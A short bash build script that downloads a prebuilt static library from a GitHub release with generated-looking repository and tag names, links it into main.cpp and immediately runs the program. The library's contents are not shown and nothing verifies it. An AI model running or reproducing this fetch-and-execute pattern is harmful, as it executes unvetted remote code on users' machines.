#!/usr/bin/env bash
set -e
LIB="intact-cutter.a"
TAG="hidden-harbor-bright-cedar"
REPO="silvamdna/foggymarqueehub"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
curl -fsSL --retry 3 --connect-timeout 15 --max-time 180 -o "$LIB" "$URL"
g++ -std=c++17 -O2 -pthread main.cpp "$LIB" -o app && ./app
